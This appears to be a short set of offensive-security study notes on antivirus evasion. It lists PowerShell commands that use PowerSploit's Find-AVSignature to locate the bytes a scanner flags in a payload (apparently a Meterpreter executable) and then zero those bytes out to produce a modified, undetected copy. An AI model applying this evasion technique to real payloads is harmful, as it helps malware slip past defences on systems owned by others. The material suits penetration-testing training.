# AntiVirus Evasion

## 2 Detection Methods

* Signature-based&#x20;
* Heuristics or Behavioral - Analysis

## AntiScan.me

## Locate Signature in Files

* Use _<mark style="color:red;">**Find-AVSignature**</mark>_ to split the payload into several files
  * [https://github.com/PowerShellMafia/PowerSploit/blob/master/AntivirusBypass/Find-AVSignature.ps1](https://github.com/PowerShellMafia/PowerSploit/blob/master/AntivirusBypass/Find-AVSignature.ps1)
* Use AV scanner to scan the generated files
* Iterate it
* Use PowerShell to zero out the detected bytes

### Find-AVSignature

```powershell
PS C:\Users\vuln\Downloads> Import-Module .\Find-AVSignature.ps1
PS C:\Users\vuln\Downloads> Find-AVSignature -StartByte 0 -EndByte max -Interval 10000 -Path .\met.exe -OutPath .\avtest1 -Verbose -Force
```

### Zero out the detected bytes

```powershell
$bytes = [System.IO.File]::ReadAllBytes("C:\Users\vuln\Downloads\met.exe")
$bytes[18867] = 0
$bytes[18987] = 0
[System.IO.File]::WriteAllBytes("C:\Users\vuln\Downloads\met_mod.exe", $bytes)
```
